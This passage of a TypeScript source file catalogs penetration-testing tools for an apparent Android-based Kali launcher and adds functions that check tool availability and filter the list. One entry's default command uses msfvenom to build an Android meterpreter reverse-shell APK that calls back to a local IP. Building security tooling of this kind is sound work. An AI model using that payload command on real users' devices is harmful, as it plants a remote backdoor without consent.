    summary: 'Software reverse engineering analyzer for ARM64 & x86 native libraries (.so).',
    packageName: 'ghidra',
    version: '11.2.1',
    defaultCommand: 'analyzeHeadless ~/loot proj -import libnative.so',
    sampleFlags: ['-import', '-analysisTimeoutPerFile'],
    runner: 'malware',
    androidCompatibility: 'CLI / Desktop Resource',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install ghidra (Requires JDK 17+ & KeX/desktop)',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Copy Install & CLI',
    documentation: 'Heavy memory footprint; prefer headless mode or desktop workstation for large .so libraries.',
  },
  {
    id: 'msfconsole',
    name: 'Exploit & MSF Suite',
    binary: 'msfconsole',
    category: 'Exploitation Tools',
    toolboxDomain: 'Malware',
    summary: 'Metasploit payload builder, multi/handler RC scripts, and Exploit-DB archive.',
    packageName: 'metasploit-framework',
    version: '6.4.49',
    defaultCommand: 'msfconsole -q',
    sampleFlags: ['-q', '-x', '-r resource.rc'],
    runner: 'exploit',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install metasploit-framework',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Runs cleanly in NetHunter chroot without root (binds ports >1024).',
  },
  {
    id: 'msfvenom',
    name: 'MSFvenom Generator',
    binary: 'msfvenom',
    category: 'Exploitation Tools',
    toolboxDomain: 'Malware',
    summary: 'Generate lab Android APK and ARM64 ELF test payloads with handler RC scripts.',
    packageName: 'metasploit-framework',
    version: '6.4.49',
    defaultCommand: 'msfvenom -p android/meterpreter/reverse_tcp LHOST=192.168.1.42 LPORT=4444 -o ~/loot/app.apk',
    sampleFlags: ['-p', 'LHOST=', 'LPORT=', '-f elf'],
    runner: 'exploit',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install metasploit-framework',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Authorized lab usage only.',
  },
  {
    id: 'searchsploit',
    name: 'SearchSploit DB',
    binary: 'searchsploit',
    category: 'Exploitation Tools',
    toolboxDomain: 'Malware',
    summary: 'Offline Exploit-DB archive search for CVEs, PoCs, and security advisories.',
    packageName: 'exploitdb',
    version: '2026.1',
    defaultCommand: 'searchsploit openssh',
    sampleFlags: ['--cve', '-w', '-m', '--json'],
    runner: 'exploit',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'sudo apt install exploitdb',
    runtimeEnv: 'NetHunter',
    launchMethod: 'Interactive Workbench',
    documentation: 'Offline advisory lookup.',
  },

  // ANDROID
  {
    id: 'adb-wireless',
    name: 'ADB Wireless & Diagnostics',
    binary: 'adb',
    category: 'System & Reporting',
    toolboxDomain: 'Android',
    summary: 'Pair Android 16 Wireless Debugging directly from Termux to inspect logs, packages, and permissions.',
    packageName: 'android-tools',
    version: '35.0.2',
    defaultCommand: 'adb pair 127.0.0.1:37099 && adb shell pm list packages -3',
    sampleFlags: ['pair', 'connect', 'shell dumpsys package', 'logcat'],
    runner: 'android',
    pinnedByDefault: true,
    androidCompatibility: 'Android 16 Native / ADB',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install android-tools  |  sudo apt install adb',
    runtimeEnv: 'Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Enables elevated shell diagnostics on unrooted TECNO Android 16 via Wireless Debugging.',
  },
  {
    id: 'apktool',
    name: 'Apktool Decompiler',
    binary: 'apktool',
    category: 'Reverse Engineering',
    toolboxDomain: 'Android',
    summary: 'Decode Android APK resources, smali bytecode, and AndroidManifest.xml permissions.',
    packageName: 'apktool',
    version: '2.10.0',
    defaultCommand: 'apktool d target.apk -o ~/loot/apk_out',
    sampleFlags: ['d', 'b', '--no-res'],
    runner: 'android',
    androidCompatibility: 'Rootless Compatible',
    rootRequirement: 'No Root',
    installRequirement: 'pkg install apktool  |  sudo apt install apktool',
    runtimeEnv: 'NetHunter / Termux',
    launchMethod: 'Interactive Workbench',
    documentation: 'Combine decoded AndroidManifest.xml with the built-in Permission Auditor.',
  },
  {
    id: 'permission-inspector',
    name: 'Android Permission Inspector',
    binary: 'dumpsys',
    category: 'Vulnerability Analysis',
    toolboxDomain: 'Android',
    summary: 'Audit AndroidManifest.xml permissions, detect toxic privilege combos, and verify Android 16 safeguards.',
    packageName: 'kali-spark-builtin',
    version: '1.0.0',
    defaultCommand: 'adb shell dumpsys package com.example.app',
    sampleFlags: ['--audit-manifest', '--toxic-combos'],
    runner: 'android',
    pinnedByDefault: true,
    androidCompatibility: 'Built-in Workstation Tool',
    rootRequirement: 'No Root',
    installRequirement: 'Built-in Inspector (Paste AndroidManifest.xml or permission list)',
    runtimeEnv: 'Built-in',
    launchMethod: 'Interactive Workbench',
    documentation: 'Runs locally inside Kali Spark with zero privileges required.',
  },
  {
    id: 'termux-api',
    name: 'Termux:API Hardware Bridge',
    binary: 'termux-battery-status',
    category: 'System & Reporting',
    toolboxDomain: 'Android',
    summary: 'Access Android battery, Wi-Fi info, clipboard, notifications, and sensors from Termux CLI.',
    packageName: 'termux-api',
    version: '0.50.1',
    defaultCommand: 'termux-battery-status && termux-wifi-connectioninfo',
    sampleFlags: ['termux-battery-status', 'termux-wifi-connectioninfo', 'termux-telephony-deviceinfo'],
    runner: 'android',
    androidCompatibility: 'Android 16 Native / ADB',
    rootRequirement: 'No Root',
    installRequirement: 'Install Termux:API from F-Droid + pkg install termux-api',
    runtimeEnv: 'Termux',
    launchMethod: 'Android Intent',
    targetPackageId: 'com.termux.api',
    documentation: 'Install both the Termux:API APK (F-Droid) and the `termux-api` package inside Termux.',
  },

  // SYSTEM / SHELL UTILITIES
  {
    id: 'zsh-terminal',
    name: 'Kali Zsh Terminal',
    binary: 'zsh',
    category: 'System & Reporting',
    toolboxDomain: 'System',
    summary: 'Interactive ARM64 NetHunter shell with quick-keys, pipes, and persistent virtual filesystem.',
    packageName: 'kali-defaults',
    version: '5.9-6',
    defaultCommand: 'neofetch',
    sampleFlags: ['-l', '-c', '--login'],
    runner: 'terminal',
    pinnedByDefault: true,
    androidCompatibility: 'Built-in Workstation Tool',
    rootRequirement: 'No Root',
    installRequirement: 'Built-in + NetHunter Chroot',
    runtimeEnv: 'Built-in',
    launchMethod: 'Kali / Termux Terminal',
    documentation: 'Integrated workstation shell supporting virtual FS, pipes, and quick commands.',
  },
  {
    id: 'kali-system',
    name: 'System, Services & APT',
    binary: 'htop',
    category: 'System & Reporting',
    toolboxDomain: 'System',
    summary: 'Monitor hardware telemetry, manage daemons (SSH/PostgreSQL/Tor), and inspect packages.',
    packageName: 'kali-linux-default',
    version: '2026.2',
    defaultCommand: 'htop',
    sampleFlags: ['service --status-all', 'ss -tulnp', 'apt list'],
    runner: 'system',
    pinnedByDefault: true,
    androidCompatibility: 'Built-in Workstation Tool',
    rootRequirement: 'No Root',
    installRequirement: 'Built-in System Manager',
    runtimeEnv: 'Built-in',
    launchMethod: 'Interactive Workbench',
    documentation: 'Manages workstation services and synced virtual APT state.',
  },
  {
    id: 'files-app',
    name: 'Kali Files',
    binary: 'thunar',
    category: 'System & Reporting',
    toolboxDomain: 'System',
    summary: 'Browse /home/kali, wordlists, captured loot, scripts, and system configs.',
    packageName: 'thunar',
    version: '4.20.2',
    defaultCommand: 'ls -la /home/kali',
    sampleFlags: ['/home/kali', '/usr/share/wordlists', '/etc'],
    runner: 'files',
    pinnedByDefault: true,
    androidCompatibility: 'Built-in Workstation Tool',
    rootRequirement: 'No Root',
    installRequirement: 'Built-in File Manager',
    runtimeEnv: 'Built-in',
    launchMethod: 'Interactive Workbench',
    documentation: 'Directly reads and writes the shared /home/kali workspace.',
  },
  {
    id: 'nethunter-settings',
    name: 'Workstation Settings',
    binary: 'nethunter',
    category: 'System & Reporting',
    toolboxDomain: 'System',
    summary: 'Configure wallpapers, theme, companion loopback URL, and PWA/APK setup.',
    packageName: 'kali-nethunter',
    version: '2026.2-arm64',
    defaultCommand: 'uname -a',
    sampleFlags: ['kex status', 'chroot status'],
    runner: 'settings',
    pinnedByDefault: true,
    androidCompatibility: 'Built-in Workstation Tool',
    rootRequirement: 'No Root',
    installRequirement: 'Built-in Settings',
    runtimeEnv: 'Built-in',
    launchMethod: 'Interactive Workbench',
    documentation: 'Configures Kali Spark launcher preferences.',
  },
];

export interface ToolAvailabilityEvaluation {
  status: 'Built-in Ready' | 'Installed (Verified)' | 'Not Installed' | 'Unverified (Web Preview)';
  ready: boolean;
  note: string;
}

export function evaluateToolAvailability(
  tool: KaliTool,
  env: EnvironmentStatus
): ToolAvailabilityEvaluation {
  if (tool.runtimeEnv === 'Built-in' || tool.androidCompatibility === 'Built-in Workstation Tool') {
    return {
      status: 'Built-in Ready',
      ready: true,
      note: 'Runs locally inside Kali Spark without external installs.',
    };
  }

  // If authenticated local companion verified binary presence
  if (env.companion.connected && env.companion.availableBinaries.includes(tool.binary)) {
    return {
      status: 'Installed (Verified)',
      ready: true,
      note: `Verified via local companion (${tool.binary} found in PATH).`,
    };
  }

  // Check native Android APK visibility for Termux / NetHunter / KeX
  if (env.runtimeMode === 'android-apk') {
    if (tool.targetPackageId === 'com.termux.api') {
      const p: PackagePresence = env.packages.termuxApi;
      return p === 'installed'
        ? { status: 'Installed (Verified)', ready: true, note: 'com.termux.api detected on device.' }
        : { status: 'Not Installed', ready: false, note: 'Install Termux:API from F-Droid.' };
    }
    if (tool.runtimeEnv === 'Termux') {
      if (env.packages.termux === 'not-installed') {
        return { status: 'Not Installed', ready: false, note: 'Termux app (com.termux) is not installed.' };
      }
      return env.companion.connected
        ? { status: 'Not Installed', ready: false, note: `${tool.binary} not reported by companion PATH.` }
        : { status: 'Unverified (Web Preview)', ready: false, note: 'Termux app detected; verify CLI binary via companion.' };
    }
    if (tool.runtimeEnv === 'NetHunter' || tool.runtimeEnv === 'NetHunter / Termux') {
      if (env.packages.nethunter === 'not-installed' && env.packages.termux === 'not-installed') {
        return {
          status: 'Not Installed',
          ready: false,
          note: 'Neither NetHunter nor Termux Android app is installed on this device.',
        };
      }
    }
  }

  return {
    status: 'Unverified (Web Preview)',
    ready: false,
    note:
      env.runtimeMode === 'browser-pwa'
        ? 'Browser sandbox cannot inspect Android packages — install APK or connect local companion.'
        : 'Connect local companion daemon to verify CLI binary in PATH.',
  };
}

export function launchToolLabel(tool: KaliTool): string {
  switch (tool.launchMethod) {
    case 'Interactive Workbench':
      return 'Open Lab';
    case 'Kali / Termux Terminal':
      return 'Open Terminal';
    case 'Android Intent':
      return 'Launch App';
    default:
      return 'Open Guide';
  }
}

export function filterTools(
  tools: KaliTool[],
  query: string,
  category: KaliCategory
): KaliTool[] {
  const normalized = query.trim().toLowerCase();
  return tools.filter((tool) => {
    const matchesCategory = category === 'All' || tool.category === category;
    if (!matchesCategory) return false;
    if (!normalized) return true;
    return (
      tool.name.toLowerCase().includes(normalized) ||
      tool.binary.toLowerCase().includes(normalized) ||
      tool.summary.toLowerCase().includes(normalized) ||
      tool.packageName.toLowerCase().includes(normalized) ||
      tool.category.toLowerCase().includes(normalized)
    );
  });
}

export function filterToolsByDomain(
  tools: KaliTool[],
  query: string,
  domain: 'All' | ToolboxDomain
): KaliTool[] {
  const normalized = query.trim().toLowerCase();
  return tools.filter((tool) => {
    const matchesDomain =
      domain === 'All' ? tool.toolboxDomain !== 'System' : tool.toolboxDomain === domain;
    if (!matchesDomain) return false;
    if (!normalized) return true;
    return (
      tool.name.toLowerCase().includes(normalized) ||
      tool.binary.toLowerCase().includes(normalized) ||
      tool.summary.toLowerCase().includes(normalized) ||
      tool.packageName.toLowerCase().includes(normalized) ||
      tool.toolboxDomain.toLowerCase().includes(normalized)
    );
  });
}

export function getCategoryCounts(tools: KaliTool[]): Record<KaliCategory, number> {
  const counts = {} as Record<KaliCategory, number>;
  for (const cat of KALI_CATEGORIES) {
    counts[cat] = cat === 'All' ? tools.length : 0;
  }
  for (const tool of tools) {
    counts[tool.category] = (counts[tool.category] ?? 0) + 1;
  }
  return counts;
}

export function getDomainCounts(tools: KaliTool[]): Record<'All' | ToolboxDomain, number> {
  const counts = {
    All: 0,
    Network: 0,
    Web: 0,
    Wireless: 0,
    Password: 0,
    Forensics: 0,
    Malware: 0,
    Android: 0,
  };
  for (const tool of tools) {
    if (tool.toolboxDomain !== 'System') {
      counts.All += 1;
      counts[tool.toolboxDomain] += 1;
    }
  }
  return counts;
}
